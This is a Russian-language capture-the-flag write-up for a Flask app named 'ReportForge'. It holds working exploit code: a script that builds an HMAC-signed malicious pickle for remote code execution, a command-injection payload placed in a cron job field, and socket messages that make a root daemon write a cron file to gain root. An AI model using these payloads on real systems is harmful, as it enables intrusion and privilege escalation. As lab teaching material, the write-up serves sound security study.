# ReportForge: путь решения (2 флага)

## 0. Полный план

Дано: Flask-приложение «ReportForge» (регистрация, отчёты, экспорт/импорт
бэкапов `.rfbak`, sharing). Задача: «Start with the app… find your way to
root» — два флага, каждый по 100 очков.

Цепочка, которая сработала:

1. **Разведка** — найти открытый `.git/` и вытащить исходники + секретный
   ключ HMAC.
2. **Получить RCE от `www-data`** — подписанный pickle в импорте бэкапа
   (`pickle.loads` после проверки HMAC).
3. **Получить RCE от `analyst`** — cron `process-queue.sh` подставляет
   `output_name` из `.job` в `sh -c` без кавычек (command injection).
4. **Flag 1** — читаем `/home/analyst/user.txt`.
5. **Root** — root-демон `reportd` слушает `/run/reportd.sock`
   (`root:analyst 0660`); протокол `1001|WRITE|<path>|<data>` позволяет
   писать произвольные файлы от root → кладём `/etc/cron.d/rfroot`.
6. **Flag 2** — cron от root копирует `/root/flag*` в читаемое место,
   забираем.

## 1. Разведка и добыча исходников: открытый `.git/`

На `http://HOST:PORT/` — приложение с логином. Регистрируемся
(`/register`), заходим. Быстрые проверки:

```text
/admin, /robots.txt, /static/, /debug, /api, /healthz  → 404
/.git/HEAD, /.git/index, /.git/refs/heads/main          → 200 !
```

В `app.py` маршрут:

```python
@app.route("/.git/<path:filename>")
def git_files(filename):
    if ".." in filename:
        abort(404)
    gitdir = os.path.realpath(os.path.join(REPO_DIR, ".git"))
    rp = os.path.realpath(os.path.join(gitdir, filename))
    if rp.startswith(gitdir + os.sep) and os.path.isfile(rp):
        return send_file(rp)
    abort(404)
```

Открыт **dumb HTTP-git**: из `/.git/HEAD`, `/.git/refs/heads/master` узнаём
хеш коммита, скачиваем объекты `/.git/objects/xx/yyy…`, распаковываем
zlib — это полный исходник приложения и прошлые версии.

`scripts/gitdump.py` — обход дерева git-объектов:

```python
def obj(sha):
    return zlib.decompress(get("/objects/%s/%s" % (sha[:2], sha[2:])))
```

В исходнике `app.py` находим главное:

```python
SECRET_KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def _sign(raw):
    return hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()

@app.route("/report/<int:rid>/export")
def export_report(rid):
    ...
    payload = {"title": ..., "body": ..., "tags": ...}
    raw = pickle.dumps(payload)
    blob = base64.b64encode(raw).decode()
    content = f"{_sign(raw)}.{blob}"          # HMAC-SHA256 + b64(pickle)
    return Response(content, ...)

@app.route("/report/import", methods=["GET", "POST"])
def import_report():
    ...
    sig, blob = content.strip().split(".", 1)
    raw = base64.b64decode(blob)
    if not hmac.compare_digest(sig, _sign(raw)):
        flash("Invalid backup signature.")
        return ...
    data = pickle.loads(raw)                   # <-- unpickle доверенного формата
    db.execute("INSERT INTO reports ...", (..., str(data.get("title","")), ...))
```

**Ключевое:** импорт проверяет **HMAC-подпись** (ключ известен из git), затем
делает `pickle.loads(raw)` и подставляет `.get("title")`, `.get("body")` и т.д.
Значит, имея ключ, мы можем **подписать произвольный pickle**, который при
`loads` выполнит код.

## 2. Подписанный pickle → RCE от www-data

Генерим объект с `__reduce__ -> (eval, ("...",))`: при распаковке вызовется
`eval(expr)`. Через `eval` запускаем `subprocess` и **кладём вывод команды в
поля title/body будущего отчёта** — так результат виден в UI.

```python
# scripts/mk2.py
import pickle, base64, hmac, hashlib
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

cmd = "import os,subprocess;print('---FILES---');print(os.listdir('/'));..."
class E:
    def __reduce__(self):
        return (eval, ("{'title':'rce','body':__import__('subprocess').run(['python3','-c',%r],"
                       "capture_output=True,text=True).stdout,'tags':''}" % cmd,))
raw = pickle.dumps(E())
sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
open("payload.rfbak", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
```

Отправляем файл в `POST /report/import` (multipart, поле `backup`). После
импорта отчёт `rceN` содержит stdout команды — RCE подтверждён:

```text
---FLAG---
noflag / norootflag / notxt
/: total … bin boot dev etc home lib lib64 … entrypoint.sh
/var/spool/reportforge — файлы наших отчётов
```

Работаем от **www-data (uid=33)**. `find / -maxdepth 3 -iname '*flag*'` —
пусто, `/root` недоступен. Дальше изучаем систему.

## 3. Анатомия системы и переход www-data → analyst

Разведка через тот же pickle-RCE:

```text
---CRON---
/etc/cron.d/reportforge:  * * * * * analyst /opt/reportforge/bin/process-queue.sh
---PS---
reportd (root), процесс 2; app.py (www-data)
---SOCK---
srw-rw---- 1 root analyst /run/reportd.sock
---USERS---
analyst:x:1002:1002::/home/analyst:/bin/bash   (группа analyst = root? uid=1002)
/home/analyst/user.txt  640 analyst:analyst   ← не читается www-data
```

`process-queue.sh` (root-владелец, 755, но его логика тривиальна):

```sh
#!/bin/sh
# по файлам /var/spool/reportforge/*.job:
rid=$(grep '^report_id:' "$job" | cut -d' ' -f2)
name=$(grep '^output_name:' "$job" | cut -d' ' -f2)
sh -c "cp $RENDERED/$rid.html $EXPORTS/$name.rfbak 2>/dev/null"
```

**Уязвимость:** `$name` подставляется в `sh -c` **без кавычек** — command
injection. Крон выполняется под `analyst`. Значит, если мы (www-data) можем
положить `.job` в `/var/spool/reportforge` (каталог writable), то получим
RCE от analyst.

Проверка: через pickle-RCE пишем job:

```
report_id: 1
output_name: q; sh /var/spool/reportforge/sp.sh > /var/spool/reportforge/s.out 2>&1; #
```

Скрипт `sp.sh` пишет `id` и читает `/home/analyst/user.txt`. Ждём минуту —
cron отрабатывает. Получаем отчёт с результатом:

```text
== ID
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
== USER
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

## 4. Flag 1

```
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

Платформа: `isAccepted: true` (100 pts). Это флаг уровня **analyst**
(`/home/analyst/user.txt`). Задача на странице показывает «1 of 2 flags».

## 5. Путь к root: демон reportd

Анализ analyst-шеллингом:

```text
---SOCK---
srw-rw---- 1 root analyst 0 Dec 5 07:28 /run/reportd.sock
```

Сокет доступен владельцу `root` и группе `analyst`. Мы — analyst (группа
analyst), значит **можем подключаться к сокету root-демона**.

`/usr/local/sbin/reportd` — бинарь, запущенный как root (PID 2). Права
`-rwxr-xr-x` (не SUID): читается всеми. Выгружаем его через pickle-RCE:

```text
cp /proc/2/exe /var/spool/reportforge/reportd.bin   (или /usr/local/sbin/reportd)
```

Смотрим strings:

```text
"DENIED: not authorized"
"ERROR: cannot open %s"
"OK: wrote %zu bytes to %s"
"bad request"
"1001" "WRITE"
```

Протокол (восстановлен по строкам и пробам):

```
1001|WRITE|<path>|<data>
```

Проверка пробами на сокете: любые другие команды → `DENIED: not authorized`.
`atoi(f[0]) == 1001 && strcmp(f[1], "WRITE") == 0` → `fopen(f[2], "w")` +
`fputs(f[3])` — **запись произвольного файла от имени root**.

`scripts/root1.py` (анализ) и `scripts/root2.py` (итог):

```python
msg = b"1001|WRITE|/tmp/rdprobe.txt|hello-from-analyst\n"
s = socket.socket(socket.AF_UNIX); s.settimeout(4); s.connect('/run/reportd.sock')
s.sendall(msg); print(s.recv(4096))
```

Ответили `OK: wrote … to /tmp/rdprobe.txt` — root-запись подтверждена.

## 6. Flag 2: root-крон через reportd

Используем root-запись, чтобы положить cron-файл:

```
1001|WRITE|/etc/cron.d/rfroot|* * * * * root /bin/sh -c 'cat /root/flag /root/flag.txt /root/root.txt 2>/dev/null > /var/spool/reportforge/rootflag.txt; chmod 666 /var/spool/reportforge/rootflag.txt'
```

Порядок действий (`root2.py`):

1. Зарегистрироваться/залогиниться в приложении (свежий инстанс `42735`).
2. Подписанным pickle-RCE записать скрипт `s3.sh` + job
   `output_name: q; sh /var/spool/reportforge/s3.sh …; #`.
3. Внутри `s3.sh` — Python-клиент к `/run/reportd.sock`, который шлёт
   `1001|WRITE|/etc/cron.d/rfroot|…`.
4. Ждём ~130 с (cron сработает как root, прочитает `/root/flag*` и запишет
   в `rootflag.txt` с `chmod 666`).
5. Подписанным pickle читаем `/var/spool/reportforge/rootflag.txt` в новый
   отчёт — забираем из UI.

Результат:

```text
== ID
uid=1002(analyst) ...
== CRON
* * * * * root /bin/sh -c 'cat /root/flag … > /var/spool/reportforge/rootflag.txt; chmod 666 …'
FLAG REPORT BODY: bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
```

Отправляем на платформе (форма `/challenge/24`):

```text
Flag Accepted
Congratulations!! The flag you submitted was accepted, and you have been
awarded 100 points.
```

## 7. Итоговые флаги

```text
Flag 1 (analyst, /home/analyst/user.txt):  bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
Flag 2 (root,    /root/flag*):              bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
```

Задача ReportForge закрыта полностью: 200/200.

## 8. Скрипты и как запускать

Все скрипты в `scripts/`; внутри каждой стадии URL `B`/`HOST` захардкожен
на рабочий инстанс (перед запуском заменить на свой свежий порт).

```bash
# 1) Добыть исходники из открытого .git
python gitdump.py <out_dir> <commit>

# 2) Сгенерировать подписанный pickle-RCE (читать файлы / выполнить команду)
python mk2.py payload.rfbak
# затем POST /report/import с этим файлом; результат — в новом отчёте

# 3) RCE от analyst: записать job со скриптом
#    (см. cmd7.sh / pwn7.py — запись job, ожидание cron, чтение user.txt)

# 4) Выгрузить reportd и убедиться в протоколе 1001|WRITE
python dump_full.py            # выгрузка /usr/local/sbin/reportd по частям
python extract.py              # пересборка из base64-отчётов
python sp2.sh / sp3.sh         # пробы сокета и strings бинаря

# 5) Root: положить /etc/cron.d/rfroot через reportd, забрать rootflag
python root1.py    # запись probe + cron (проверка)
python root2.py    # итог: ожидание cron, чтение rootflag.txt
```

Проверено на живых инстансах `35857` и `42735`; весь путь детерминирован и
воспроизводим на свежем инстансе: регистрация → git-дамп → pickle-RCE →
job-injection(cron) → analyst/user.txt → reportd WRITE → root flag.

## 9. Что не сработало и почему

- **Читать /root напрямую с www-data**: прав нет, find по flag пуст.
- **SUID/`sudo -n -l`**: sudo требует пароль, SUID-бинарей нет.
- **`.git` path traversal (`..`)**: явный `abort(404)` на `..`, обход не вышел.
- **Сломать HMAC**: ключ в исходнике — подпись знаем, ломать не нужно.
- **reportd как SUID**: бинарь `-rwxr-xr-x`, не SUID; но `reportd` уже
  запущен **root** и слушает сокет, доступный группе analyst — этого хватило.
- **Прямая запись в /root через cron-джобу**: cron `process-queue.sh`
  работает от analyst и пишет только в `/home/analyst/exports`; корневой
  кроны мы ставим сами через reportd.

## 10. Уроки

- Если в приложении есть `.git/` — это не «мелочь», а готовый RCE-кит:
  исходники + секреты для HMAC/подписей.
- `pickle.loads` даже после проверки подписи = RCE, если ключ подписи
  утёк (а он утёк в git).
- «Безобидная» подстановка строки в `sh -c` — command injection; крон +
  writable spool = стабильный RCE от другого пользователя.
- Unix-сокет root-демона с группой = root-запись файлов: `1001|WRITE` —
  классический «protect the daemon, not the socket».
- Многофлаговые задачи: каждый флаг открывается своим слоем (app → analyst →
  root), и все слои видны как отдельные «флаги» на странице задачи.